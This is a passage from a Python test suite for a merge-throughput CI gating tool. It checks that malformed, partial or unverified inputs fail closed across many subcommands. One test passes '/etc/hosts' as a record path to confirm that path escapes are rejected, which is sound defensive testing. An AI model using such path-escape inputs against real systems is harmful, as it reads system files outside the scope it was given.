    payload = {"required": ["a"], "total_count": 3, "check_runs": [
        {"name": "a", "status": "completed", "conclusion": "success",
         "details_url": "x/1", "app": {"slug": "g"}, "workflow": "w"}]}
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_main_gate_sentinel_shim_removed():
    assert run_check("main-gate", json={"main_gate": "GREEN"}) == 2
    assert run_check("main-gate", json={"mergify_mergeable": "MERGEABLE"},
                     strict=True) == 2


def test_verdict_from_check_runs_non_red_is_not_green():
    run = {"name": "x", "status": "completed", "conclusion": "cancelled",
           "details_url": "x/1", "workflow": "w"}
    assert mt.verdict_from_check_runs([run]) == "NON_RED"
    assert mt.main_gate([run]) == "NON_RED"


def test_merge_pages_object_and_list_streams():
    assert mt._merge_pages([["a"], ["b"]]) == ["a", "b"]
    # A differing scalar must not be silently clobbered by a later page.
    merged = mt._merge_pages([
        {"total_count": 100, "check_runs": [1]},
        {"total_count": 5, "check_runs": [2]},
    ])
    assert merged == {"total_count": 100, "check_runs": [1, 2]}
    assert mt._merge_pages([]) == []


def test_queue_eta_claimed_total_without_items_is_2():
    assert run_check("queue-eta", json={"total_count": 5000, "max_eta_minutes": 1},
                     max=120, min_depth=50) == 2


def test_gap_record_path_escape_is_2():
    p = _gap_payload()
    p["gap"]["terms"]["effective_parallel"]["record"] = "/etc/hosts"
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_durations_map_three_way():
    ok = {"durations_map": {"age_days": 3, "sampled_keys": 15, "tolerance": 0.5},
          "diverged": [], "read_ok": True}
    assert run_check("durations-map", json=ok, max_age_days=14) == 0
    stale = {"durations_map": {"age_days": 30, "sampled_keys": 15, "tolerance": 0.5},
             "diverged": [], "read_ok": True}
    assert run_check("durations-map", json=stale, max_age_days=14) == 1
    diverged = {"durations_map": {"age_days": 3, "sampled_keys": 15, "tolerance": 0.5},
                "diverged": ["test_x.py"], "read_ok": True}
    assert run_check("durations-map", json=diverged, max_age_days=14) == 1
    assert run_check("durations-map", json={}) == 2


def test_durations_map_empty_projection_is_2():
    payload = {"durations_map": {"age_days": 1, "sampled_keys": 0, "tolerance": 0.5},
               "diverged": [], "read_ok": True}
    assert run_check("durations-map", json=payload, max_age_days=14) == 2


def test_durations_map_zero_byte_read_is_2():
    payload = {"durations_map": {"age_days": 1, "sampled_keys": 15, "tolerance": 0.5},
               "diverged": [], "read_ok": False}
    assert run_check("durations-map", json=payload, max_age_days=14) == 2


# ---------------------------------------------------------------------------
# --or-artifact: typed INTEGER ceiling, section-anchored, range-validated.
# ---------------------------------------------------------------------------

ARTIFACT = """\
# Measurements

## ceiling
ceiling_prs_per_day: 234
ceiling_source: effective_parallel,effective_batch,cycle_minutes
effective_parallel: 3
effective_batch: 2
cycle_minutes: 37

## other
ceiling_prs_per_day: 999
"""


def _artifact(tmp_path, text: str) -> str:
    p = tmp_path / "meas.md"
    p.write_text(text)
    return str(p)


def test_read_ok_zero_is_a_failed_read():
    payload = {"items": [{"number": i, "conflicting": False} for i in range(12)],
               "total_count": 12, "read_ok": 0}
    assert run_check("conflicts", json=payload, max=5) == 2


def test_conflicts_unprobed_branch_is_2():
    items = [{"number": i, "conflicting": False} for i in range(12)]
    # The production shape carries BOTH keys: conflicting False + unknown True.
    items[0] = {"number": 0, "branch": "b", "conflicting": False,
                "unknown": True}
    assert run_check("conflicts",
                     json={"items": items, "total_count": 12, "read_ok": True},
                     max=5) == 2


def test_conflicts_misshaped_item_is_2():
    """An item with no probe verdict is not "no conflict"."""
    items = [{"number": i} for i in range(12)]
    assert run_check("conflicts",
                     json={"items": items, "total_count": 12, "read_ok": True},
                     max=5) == 2


def test_conflicts_main_moved_is_2():
    payload = {"items": [{"number": i, "conflicting": False}
                          for i in range(12)],
               "total_count": 12, "read_ok": True, "main_moved": True}
    assert run_check("conflicts", json=payload, max=5) == 2


def _ceiling_payload(measured):
    terms = {
        "effective_parallel": {"value": 3, "source": "M3"},
        "effective_batch": {"value": 2, "source": "M5"},
        "cycle_minutes": {"value": 37, "source": "M2"},
    }
    return {"prs_per_day": measured, "gap": {"terms": terms}}


def test_or_artifact_accepts_typed_integer_ceiling(tmp_path):
    path = _artifact(tmp_path, ARTIFACT)
    assert run_check("prs-per-day", json=_ceiling_payload(100), min=200,
                     or_artifact=f"{path}#ceiling") == 0


def test_or_artifact_without_emitted_terms_is_2(tmp_path):
    # A self-set integer is not a derived ceiling.
    path = _artifact(tmp_path, ARTIFACT)
    assert run_check("prs-per-day", json={"prs_per_day": 100}, min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_unmeasured_is_2(tmp_path):
    path = _artifact(tmp_path, ARTIFACT)
    assert run_check("prs-per-day", json={}, min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_rejects_float(tmp_path):
    path = _artifact(tmp_path, ARTIFACT.replace("ceiling_prs_per_day: 234",
                                                "ceiling_prs_per_day: 234.5"))
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_rejects_duplicate_key(tmp_path):
    path = _artifact(tmp_path, "## ceiling\nceiling_prs_per_day: 234\n"
                               "ceiling_prs_per_day: 235\n"
                               "ceiling_source: effective_parallel,effective_batch,cycle_minutes\n")
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_rejects_key_outside_anchored_section(tmp_path):
    # The `## ceiling` section is empty; the key lives in another section.
    path = _artifact(tmp_path, "## ceiling\n\n## other\nceiling_prs_per_day: 234\n")
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_rejects_date_and_issue_number(tmp_path):
    for value in ("2026-10-01", "#5215"):
        text = f"## ceiling\nceiling_prs_per_day: {value}\n"
        path = _artifact(tmp_path, text)
        assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                         or_artifact=f"{path}#ceiling") == 2, value


def test_or_artifact_out_of_range_is_2(tmp_path):
    path = _artifact(tmp_path, "## ceiling\nceiling_prs_per_day: 200001\n"
                               "ceiling_source: effective_parallel,effective_batch,cycle_minutes\n")
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_ceiling_must_be_derived(tmp_path):
    # ceiling != round(parallel * batch * 1440 / cycle_minutes) => 2
    text = ("## ceiling\nceiling_prs_per_day: 500\n"
            "ceiling_source: effective_parallel,effective_batch,cycle_minutes\n")
    path = _artifact(tmp_path, text)
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_derived_ceiling_reconciles(tmp_path):
    # round(3 * 2 * 1440 / 37) = 234
    text = ("## ceiling\nceiling_prs_per_day: 234\n"
            "ceiling_source: effective_parallel,effective_batch,cycle_minutes\n")
    path = _artifact(tmp_path, text)
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 0


def test_or_artifact_missing_source_is_2(tmp_path):
    path = _artifact(tmp_path, "## ceiling\nceiling_prs_per_day: 234\n")
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_or_artifact_measured_exceeds_ceiling_is_1(tmp_path):
    # Below `--min`, so the ceiling branch decides; a derived ceiling of 1 is
    # exceeded by the measurement.
    text = ("## ceiling\nceiling_prs_per_day: 1\n"
            "ceiling_source: effective_parallel,effective_batch,cycle_minutes\n")
    payload = {"prs_per_day": 150, "gap": {"terms": {
        "effective_parallel": {"value": 1, "source": "M3"},
        "effective_batch": {"value": 1, "source": "M5"},
        "cycle_minutes": {"value": 1440, "source": "M2"}}}}
    assert run_check("prs-per-day", json=payload, min=200,
                     or_artifact=f"{_artifact(tmp_path, text)}#ceiling") == 1


# ---------------------------------------------------------------------------
# Partial pagination is unconditionally non-zero.
# ---------------------------------------------------------------------------

def test_partial_pagination_is_unconditional_nonzero():
    payload = {"items": [], "total_count": 0, "read_ok": True,
               "incomplete_results": True}
    assert run_check("conflicts", json=payload, max=5) == 2
    assert run_check("no-languish", json={**payload, "items": [], "total_count": 0},
                     exclude=[], require_complete=False) == 2


def test_conflicts_self_consistent_one_item_read_is_2():
    payload = {"items": [{"number": 1, "conflicting": False}],
               "total_count": 1, "read_ok": True}
    assert run_check("conflicts", json=payload, max=5) == 2


def test_min_population_can_only_raise_the_floor():
    payload = {"items": [{"number": i, "conflicting": False} for i in range(12)],
               "total_count": 12, "read_ok": True}
    assert run_check("conflicts", json=payload, max=5) == 0
    assert run_check("conflicts", json=payload, max=5, min_population=100) == 2


def test_unset_min_population_cannot_reinstate_zero():
    # --min-population '' must not lower the committed floor, nor may the floor
    # be bypassed by an empty read.
    payload = {"items": [{"number": i, "conflicting": False} for i in range(12)],
               "total_count": 12, "read_ok": True}
    assert run_check("conflicts", json=payload, max=5, min_population="") == 0
    empty = {"items": [], "total_count": 0, "read_ok": True}
    assert run_check("conflicts", json=empty, max=5, min_population="") == 2


def test_conflicts_three_way():
    clean = {"items": [{"number": i, "conflicting": False} for i in range(12)],
             "total_count": 12, "read_ok": True}
    dirty = {"total_count": 12, "read_ok": True,
             "items": [{"number": i, "conflicting": i < 7} for i in range(12)]}
    assert run_check("conflicts", json=clean, max=5) == 0
    assert run_check("conflicts", json=dirty, max=5) == 1
    assert run_check("conflicts", json={}) == 2


# ---------------------------------------------------------------------------
# Bounded merge-tree sweep.
# ---------------------------------------------------------------------------

def test_bounded_map_never_exceeds_the_bound():
    import threading
    import time as _time

    state = {"cur": 0, "max": 0}
    lock = threading.Lock()

    def work(item):
        with lock:
            state["cur"] += 1
            state["max"] = max(state["max"], state["cur"])
        _time.sleep(0.01)
        with lock:
            state["cur"] -= 1
        return item

    out = mt.bounded_map(work, list(range(9)), concurrency=3)
    assert out == list(range(9))
    assert state["max"] <= 3


def test_sweep_concurrency_validated_against_cpu(monkeypatch):
    # A bound above the hard ceiling is refused.
    monkeypatch.setenv("MERGE_THROUGHPUT_MAX_CONCURRENCY", "2")
    with pytest.raises(SystemExit):
        mt.validate_sweep_concurrency(99)


def test_merge_tree_conflict_on_missing_ref_is_unknown(tmp_path):
    repo = _scratch_repo(tmp_path)
    assert mt.merge_tree_conflict(repo, "origin/main", "origin/does-not-exist") == mt.UNKNOWN


def test_merge_tree_conflict_clean_is_false(tmp_path):
    repo = _scratch_repo(tmp_path)
    assert mt.merge_tree_conflict(repo, "origin/main", "origin/clean") is False


def test_merge_tree_conflict_detects_conflict(tmp_path):
    repo = _scratch_repo(tmp_path)
    assert mt.merge_tree_conflict(repo, "origin/main", "origin/conflicts") is True


def test_main_moved_between_fetch_and_sweep_is_unknown():
    assert mt.assert_main_unchanged("aaa", "bbb") is mt.UNKNOWN
    assert mt.assert_main_unchanged("aaa", "aaa") == "aaa"


def _scratch_repo(tmp_path: Path) -> Path:
    d = tmp_path / "scratch"
    d.mkdir()

    def run(*args):
        subprocess.run(args, cwd=d, check=True, capture_output=True)

    run("git", "init", "-q", "-b", "main")
    run("git", "config", "user.email", "t@t")
    run("git", "config", "user.name", "t")
    (d / "f.txt").write_text("base\n")
    run("git", "add", "f.txt")
    run("git", "commit", "-qm", "base")
    run("git", "update-ref", "refs/remotes/origin/main", "HEAD")
    # a diverging branch that changes the same line -> a real conflict
    run("git", "checkout", "-q", "-b", "conflicts")
    (d / "f.txt").write_text("branch-change\n")
    run("git", "commit", "-qam", "conflict")
    run("git", "update-ref", "refs/remotes/origin/conflicts", "HEAD")
    # main advances on the same line -> the two sides diverge
    run("git", "checkout", "-q", "main")
    (d / "f.txt").write_text("main-change\n")
    run("git", "commit", "-qam", "main change")
    run("git", "update-ref", "refs/remotes/origin/main", "HEAD")
    # a clean branch: appends an unrelated file
    run("git", "checkout", "-q", "-b", "clean")
    (d / "other.txt").write_text("x\n")
    run("git", "add", "other.txt")
    run("git", "commit", "-qm", "clean")
    run("git", "update-ref", "refs/remotes/origin/clean", "HEAD")
    run("git", "checkout", "-q", "main")
    return d


# ---------------------------------------------------------------------------
# Rail parity — a COMMITTED pin plus a live check when the rail is resolvable.
# ---------------------------------------------------------------------------

_RAIL_TOKENS_PATH = ROOT / "tests" / "fixtures" / "rail_surface_tokens.json"
_RAIL_TOKEN_SETS = (
    ("NON_RED_CONC", "NON_RED_CONCLUSIONS"),
    ("NON_RED_STATE", "NON_RED_STATES"),
    ("MEASURING_CONC", "MEASURING_CONCLUSIONS"),
    ("MEASURING_STATE", "MEASURING_STATES"),
    ("IN_FLIGHT_STATUS", "IN_FLIGHT_STATUSES"),
    ("NON_CODE_EVENTS", "NON_CODE_EVENTS"),
)


def test_surface_token_sets_match_the_committed_rail_record():
    """The instrument's token sets against the COMMITTED rail record.

    This half ALWAYS RUNS. `scripts/admin-merge.sh` is untracked in this repo,
    so a pin that reads only the live rail does not run on a CI runner — and
    the sets below are what the instrument treats as GREEN. A drift in any of
    them must break a test a runner actually executes.
    """
    record = _json.loads(_RAIL_TOKENS_PATH.read_text())
    for rail_name, py_name in _RAIL_TOKEN_SETS:
        assert set(record[rail_name]) == set(getattr(mt, py_name)), (
            f"{py_name} drifted from the committed rail record {rail_name}")


def test_rail_surface_token_sets_match():
    """The rail is AUTHORITATIVE for the check-surface rules (plan I6).

    SIX token sets drive its probe: the non-red allow-list and MEASURING
    predicate for EACH endpoint (check runs AND legacy statuses), the named
    in-flight statuses, and the non-code actions events (which the rail states
    as a `case` arm rather than a set). The instrument OBSERVES that rule, so
    each set is pinned here — a vendor adding a conclusion must break this test
    rather than silently widen what the instrument treats as green.

    Two halves, because they run in different places: the committed record
    above always runs, and THIS half additionally asserts the record still
    matches the live rail — so the record cannot itself go stale where the rail
    is readable.
    """
    candidates = []
    import os

    env = os.environ.get("AGENT_INFRA_PATH")
    if env:
        candidates.append(Path(env) / "scripts" / "admin-merge.sh")
    candidates.append(ROOT / "scripts" / "admin-merge.sh")
    read_any = False
    for path in candidates:
        try:
            if not path.is_file():
                continue
            body = path.read_text(errors="replace")
        except OSError:
            continue
        read_any = True
        found = {}
        for name, _py_name in _RAIL_TOKEN_SETS:
            match = re.search(rf"^{name}\s*=\s*\{{([^}}]*)\}}", body, re.M)
            if match:
                found[name] = set(re.findall(r'"([^"]+)"', match.group(1)))
        # The non-code events are a `case` ARM in the rail, not a set, so the
        # set-shaped regex above never sees them. Every matching arm is parsed
        # (a rail that splits `schedule|issues|issue_comment` into three arms is
        # read correctly), so an event REMOVED from the rail cannot stay exempt
        # here — a fail-open direction.
        arm_events = set()
        for arm in re.finditer(
                r"^\s*([a-z_]+(?:\|[a-z_]+)*)\)\s*noncode=1", body, re.M):
            arm_events |= set(arm.group(1).split("|"))
        if arm_events:
            found["NON_CODE_EVENTS"] = arm_events
        if found:
            # EVERY declared set must have been FOUND. A parser that silently
            # stops matching a set retires that pin — the failure mode is a
            # green test over an unverified set, so a missing name is loud.
            missing = {name for name, _py in _RAIL_TOKEN_SETS} - set(found)
            if missing:
                pytest.fail(f"rail readable but these token sets were not "
                            f"found: {sorted(missing)} — parity unverifiable")
            # The record must still describe the LIVE rail: otherwise the pin
            # above holds the instrument to a record that has itself gone stale.
            record = _json.loads(_RAIL_TOKENS_PATH.read_text())
            for rail_name, py_name in _RAIL_TOKEN_SETS:
                assert found[rail_name] == set(record[rail_name]), (
                    f"the committed rail record for {rail_name} no longer "
                    f"matches {path} — update the record and the instrument "
                    f"together, WITH the rail change")
                assert found[rail_name] == set(getattr(mt, py_name))
            return
    if read_any:
        pytest.fail("rail readable but its surface token sets were not found — "
                    "parity unverifiable")
    pytest.skip("agent-infra rail not resolvable on this host (operational "
                "check; the committed record above still pinned the sets)")


# ---------------------------------------------------------------------------
# CLI surface — the full declared grammar is parseable.
# ---------------------------------------------------------------------------

def _run_cli(*args):
    env = {**os.environ, "MERGE_THROUGHPUT_ALLOW_FIXTURE": "1"}
    return subprocess.run(
        [sys.executable, str(ROOT / "tools" / "merge_throughput.py"), *args],
        capture_output=True, text=True, cwd=str(ROOT), env=env)


def test_cli_json_emits_fields_without_threshold_judgement():
    out = _run_cli("--json", "--fixture", "empty")
    assert out.returncode == 0, out.stderr
    payload = _json.loads(out.stdout)
    assert payload["main_sha"] == mt.UNKNOWN
    assert "gap" in payload


def test_cli_check_unknown_input_exits_2():
    out = _run_cli("check", "conflicts", "--max", "5", "--fixture", "empty")
    assert out.returncode == 2, out.stdout + out.stderr


def test_cli_fixture_is_refused_without_the_test_optin():
    env = {k: v for k, v in os.environ.items()
           if k != "MERGE_THROUGHPUT_ALLOW_FIXTURE"}
    out = subprocess.run(
        [sys.executable, str(ROOT / "tools" / "merge_throughput.py"),
         "check", "gap", "--max", "2", "--fixture", "gap_ok"],
        capture_output=True, text=True, cwd=str(ROOT), env=env)
    assert out.returncode == 2


def test_cli_conjunct_mixed_miss_is_1():
    out = _run_cli("check", "gap", "--max", "2", "--fixture", "conjunct_mixed",
                   "--and", "fast-files-unclassified", "--max", "0")
    assert out.returncode == 1, out.stdout + out.stderr


def test_cli_conjunct_unknown_beats_miss():
    out = _run_cli("check", "gap", "--max", "2", "--fixture", "conjunct_unknown",
                   "--and", "fast-files-unclassified", "--max", "0")
    assert out.returncode == 2, out.stdout + out.stderr


def test_cli_json_check_name_maps_to_field():
    # fast-files-unclassified maps to an EMITTED field ([] under gap_ok); an
    # unmapped/path-only implementation returned "UNKNOWN".
    out = _run_cli("--json", "fast-files-unclassified", "--fixture", "gap_ok")
    assert out.returncode == 0, out.stderr
    assert _json.loads(out.stdout) == []


def test_cli_json_unmapped_check_name_exits_2():
    out = _run_cli("--json", "drain-rate", "--fixture", "empty")
    assert out.returncode == 2


def test_cli_exclude_unknown_key_is_2():
    out = _run_cli("check", "no-languish", "--exclude", "bogus", "--fixture", "empty")
    assert out.returncode == 2


def test_cli_sweep_concurrency_flag_exists():
    out = subprocess.run(
        [sys.executable, str(ROOT / "tools" / "merge_throughput.py"), "--help"],
        capture_output=True, text=True, cwd=str(ROOT))
    assert out.returncode == 0
    assert "--sweep-concurrency" in out.stdout


def test_cli_input_record_reaches_0_and_1(tmp_path):
    rec = tmp_path / "drain.json"
    rec.write_text(_json.dumps({"merges_per_hour": 12.5, "merges": 300,
                                "window_hours": 24, "verified_at": NOW}))
    good = _run_cli("check", "drain-rate", "--min", "12", "--input", str(rec),
                    "--require-fresh")
    assert good.returncode == 0, good.stdout + good.stderr
    rec.write_text(_json.dumps({"merges_per_hour": 2.0, "merges": 48,
                                "window_hours": 24, "verified_at": NOW}))
    miss = _run_cli("check", "drain-rate", "--min", "12", "--input", str(rec),
                    "--require-fresh")
    assert miss.returncode == 1, miss.stdout + miss.stderr


def test_cli_input_missing_file_is_2(tmp_path):
    out = _run_cli("check", "drain-rate", "--min", "12",
                   "--input", str(tmp_path / "nope.json"))
    assert out.returncode == 2


def test_cli_triage_fixture_row_shape():
    out = _run_cli("--triage", "--emit", "rows", "--fixture", "empty")
    assert out.returncode == 0, out.stderr
    rows = _json.loads(out.stdout)
    assert rows and set(rows[0]) == set(mt.TRIAGE_SCHEMA_KEYS)
    # Task 5 owns the taxonomy; the fixture row is a real first-match bucket.
    assert rows[0]["bucket"] == "eligible"
    assert rows[0]["hard_stop"] is False
    assert rows[0]["terminal_decision"] is False
    assert rows[0]["superseded_by"] == mt.UNKNOWN


def test_cli_json_missing_field_path_exits_2():
    out = _run_cli("--json", ".gap.nope.deep", "--fixture", "empty")
    assert out.returncode == 2


def test_cli_json_accepts_an_input_record(tmp_path):
    """`--json <path>` must be feedable a record (M1 reads `.gap`)."""
    rec = tmp_path / "gap.json"
    rec.write_text(_json.dumps({"gap": {"value": 1.5, "terms": {}}}))
    out = _run_cli("--json", ".gap.value", "--input", str(rec))
    assert out.returncode == 0, out.stderr
    assert _json.loads(out.stdout) == 1.5


def test_cli_json_unparsable_input_is_2(tmp_path):
    rec = tmp_path / "bad.json"
    rec.write_text("not json")
    out = _run_cli("--json", ".gap", "--input", str(rec))
    assert out.returncode == 2


def test_cli_json_bare_form_exits_0():
    out = _run_cli("--json", "--fixture", "empty")
    assert out.returncode == 0, out.stderr
    assert "gap" in _json.loads(out.stdout)


# ---------------------------------------------------------------------------
# Round-4 hardening: fail-closed on unvalidated flags and unobserved elements.
# ---------------------------------------------------------------------------

def test_cli_numeric_flags_reject_empty_and_garbage():
    for flag in ("--min-headroom", "--min-depth", "--pr", "--min-population"):
        empty = _run_cli("check", "capacity", flag, "")
        assert empty.returncode == 2, (flag, empty.stdout + empty.stderr)
        garbage = _run_cli("check", "capacity", flag, "abc")
        assert garbage.returncode == 2, (flag, garbage.stdout + garbage.stderr)


def test_cli_numeric_flag_may_not_swallow_the_next_flag():
    out = _run_cli("check", "capacity", "--min-headroom", "--require-fresh")
    assert out.returncode == 2


def test_cli_or_artifact_empty_is_2():
    out = _run_cli("check", "prs-per-day", "--min", "200", "--or-artifact", "")
    assert out.returncode == 2


def test_or_artifact_empty_string_is_2():
    assert run_check("prs-per-day", json={"prs_per_day": 250}, min=200,
                     or_artifact="") == 2


def test_non_finite_numbers_are_not_measurements():
    assert mt._is_num(float("inf")) is False
    assert mt._is_num(float("nan")) is False
    assert mt._as_number(float("inf")) is None
    assert mt._as_number("nan") is None
    assert run_check("prs-per-day", json={"prs_per_day": float("inf")},
                     min=200) == 2


def test_queue_eta_non_empty_population_without_etas_is_2():
    payload = {"items": [{"eta_minutes": "UNKNOWN"}], "total_count": 1,
               "read_ok": True, "max_eta_minutes": 60}
    assert run_check("queue-eta", json=payload, max=120, min_depth=1) == 2


def test_batch_size_self_set_max_without_events_is_2():
    payload = {"events": 5, "batch_sizes": [], "max_batch_size": 3,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, min_depth=1,
                     require_fresh=True) == 2


def test_gap_value_must_match_the_m3_record(gap_repo):
    p = _gap_payload()
    p["gap"]["terms"]["effective_parallel"]["value"] = 99
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_gap_fewer_than_six_terms_is_2(gap_repo):
    p = _gap_payload()
    p["gap"]["terms"].pop("wait")
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_gap_unknown_value_with_valid_terms_is_2(gap_repo):
    p = _gap_payload(2.0)
    p["gap"]["value"] = "UNKNOWN"
    assert run_check("gap", json=p, max=2, require_fresh=True) == 2


def test_no_languish_non_boolean_movement_is_2():
    payload = {"total_count": 12, "read_ok": True,
               "items": [{"number": i, "classification": "open",
                          "moved_in_window": "false"} for i in range(12)]}
    assert run_check("no-languish", json=payload, exclude=[],
                     require_complete=True) == 2


def test_no_languish_unset_superseded_by_keeps_the_row_active():
    items = [{"number": i, "classification": "open", "moved_in_window": False,
              "superseded_by": ""} for i in range(12)]
    payload = {"items": items, "total_count": 12, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload, exclude=["superseded_by"],
                     require_complete=True) == 1


def test_attribution_backwards_clock_is_2():
    payload = {"pr": 5, "main_red": True, "verified_at": NOW,
               "red_first_observed": "2026-09-26T10:10:00Z",
               "attribution_recorded": "2026-09-26T10:00:00Z"}
    assert run_check("attribution", json=payload, pr=5, max=5) == 2


def test_parse_api_body_invalid_utf8_is_unknown():
    assert mt.parse_api_body(b"\xff\xfe\x00") is mt.UNKNOWN


def test_cli_json_parsable_non_dict_input_is_2(tmp_path):
    rec = tmp_path / "list.json"
    rec.write_text("[1, 2, 3]")
    out = _run_cli("--json", "--input", str(rec))
    assert out.returncode == 2


def test_or_artifact_plus_signed_integer_is_2(tmp_path):
    text = ARTIFACT.replace("ceiling_prs_per_day: 234",
                            "ceiling_prs_per_day: +234")
    path = _artifact(tmp_path, text)
    assert run_check("prs-per-day", json=_ceiling_payload(100), min=200,
                     or_artifact=f"{path}#ceiling") == 2


# ---------------------------------------------------------------------------
# Round-5 hardening: partial populations, per-field isolation, transport.
# ---------------------------------------------------------------------------

def test_queue_eta_partial_eta_population_is_2():
    payload = {"items": [{"eta_minutes": 10}, {"eta_minutes": "UNKNOWN"}],
               "total_count": 2, "read_ok": True, "max_eta_minutes": 10}
    assert run_check("queue-eta", json=payload, max=120, min_depth=1) == 2


def test_queue_eta_failed_or_incomplete_read_is_2():
    base = {"items": [{"eta_minutes": 10}], "total_count": 1}
    assert run_check("queue-eta", json={**base, "read_ok": False},
                     max=120, min_depth=1) == 2
    assert run_check("queue-eta", json={**base, "incomplete_results": True},
                     max=120, min_depth=1) == 2


def test_batch_size_partial_window_is_2():
    payload = {"events": 2, "batch_sizes": [2, "UNKNOWN"], "max_batch_size": 2,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, min_depth=1,
                     require_fresh=True) == 2


def test_batch_size_min_depth_floor_is_enforced():
    payload = {"events": 0, "batch_sizes": [2], "max_batch_size": 2,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, min_depth=5,
                     require_fresh=True) == 2


def test_capacity_negative_field_is_2():
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": -100,
               "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5}
    assert run_check("capacity", json=payload, max_oldest_minutes=120) == 2


@pytest.mark.parametrize("field", [
    "queued", "in_progress", "oldest_minutes",
    "capacity_at_first_failure", "configured_max_parallel_checks",
])
def test_capacity_each_field_is_individually_required(field):
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
               "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5}
    payload[field] = "UNKNOWN"
    assert run_check("capacity", json=payload, max_oldest_minutes=120) == 2


def test_capacity_fresh_field_set_is_pinned():
    assert set(mt._CAPACITY_FRESH_FIELDS) == {
        "queued", "in_progress", "oldest_minutes", "capacity_at_first_failure"}


def test_capacity_each_fresh_field_is_individually_required():
    for field in mt._CAPACITY_FRESH_FIELDS:
        payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
                   "capacity_at_first_failure": 8,
                   "configured_max_parallel_checks": 5,
                   "records": {f: {"verified_at": NOW}
                               for f in mt._CAPACITY_FRESH_FIELDS}}
        payload["records"][field] = {"verified_at": _iso(30)}
        assert run_check("capacity", json=payload, min_headroom=1,
                         require_fresh=True) == 2, field


def test_capacity_count_cannot_be_a_boolean():
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
               "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
               "items": [{"id": 1}], "total_count": True}
    assert run_check("capacity", json=payload, require_complete=True) == 2


def test_no_languish_mistyped_exclusion_is_2():
    items = [{"number": i, "classification": "open", "moved_in_window": True}
             for i in range(11)]
    items.append({"number": 11, "moved_in_window": False, "draft": "false"})
    payload = {"items": items, "total_count": 12, "read_ok": True}
    assert run_check("no-languish", json=payload, exclude=["draft"],
                     require_complete=True) == 2


def test_main_gate_missing_total_count_is_2():
    payload = {"required": ["a"], "check_runs": [_gcheck("a", "success")]}
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_merge_pages_scalar_passthrough():
    assert mt._merge_pages("scalar") == "scalar"


def test_gh_api_nonzero_exit_with_json_body_is_unknown(monkeypatch):
    monkeypatch.setattr(
        mt.subprocess, "run",
        lambda *a, **k: SimpleNamespace(returncode=1, stdout='{"a": 1}', stderr="x"))
    assert mt._gh_api("repos/o/r") is mt.UNKNOWN


def test_gh_api_retries_then_records_status(monkeypatch, capsys):
    calls = {"n": 0}

    def fake_run(cmd, **kwargs):
        calls["n"] += 1
        return SimpleNamespace(returncode=1, stdout="", stderr="boom")

    monkeypatch.setattr(mt.subprocess, "run", fake_run)
    assert mt._gh_api("repos/o/r") is mt.UNKNOWN
    assert calls["n"] == 3  # literal, not the constant under test
    assert "boom" in capsys.readouterr().err


def test_triage_rows_classifies_every_pr(monkeypatch):
    prs = [
        {"number": 1, "draft": False, "title": "a (#10)", "head": {"ref": "fix/10-a"}},
        {"number": 5136, "draft": True, "title": "h (#20)", "head": {"ref": "fix/20-h"}},
        {"number": 2, "draft": True, "title": "d (#30)", "head": {"ref": "fix/30-d"}},
    ]
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: prs)
    monkeypatch.setattr(mt, "collect_triage_conflicts",
                        lambda *a, **k: {1: (False, []), 5136: (True, ["f"]),
                                         2: (True, ["g"])})
    monkeypatch.setattr(mt, "collect_triage_stale_surface",
                        lambda *a, **k: {1: FRESH_EVIDENCE, 5136: FRESH_EVIDENCE,
                                         2: FRESH_EVIDENCE})
    monkeypatch.setattr(mt, "open_pr_total", lambda: 3)
    monkeypatch.setattr(mt, "load_triage_owner_evidence", lambda *a, **k: {})
    rows, total = mt._triage_rows()
    assert total == 3
    assert [r["bucket"] for r in rows] == ["eligible", "hard_stop", "draft"]
    assert rows[0]["conflicted_paths"] == []
    assert rows[1]["conflicted_paths"] == ["f"]
    assert rows[2]["conflict"] is True
    assert rows[0]["owner"] == mt.UNKNOWN      # no evidence -> UNKNOWN
    assert rows[0]["owning_issue"] == "10"


def test_cli_numeric_flag_cannot_disarm_a_gate(tmp_path):
    rec = tmp_path / "cap.json"
    rec.write_text(_json.dumps({
        "queued": 1, "in_progress": 1, "oldest_minutes": 60,
        "capacity_at_first_failure": 5, "configured_max_parallel_checks": 5}))
    out = _run_cli("check", "capacity", "--max-oldest-minutes", "120",
                   "--min-headroom", "abc", "--input", str(rec))
    assert out.returncode == 2, out.stdout + out.stderr


def test_cli_numeric_flag_error_names_the_flag():
    out = _run_cli("check", "capacity", "--min-headroom", "abc")
    assert out.returncode == 2
    assert "--min-headroom" in out.stderr


# ---------------------------------------------------------------------------
# Round-6 hardening: sentinels, negative arms, tolerance pinning, live reader.
# ---------------------------------------------------------------------------

def test_read_ok_sentinel_is_not_a_successful_read():
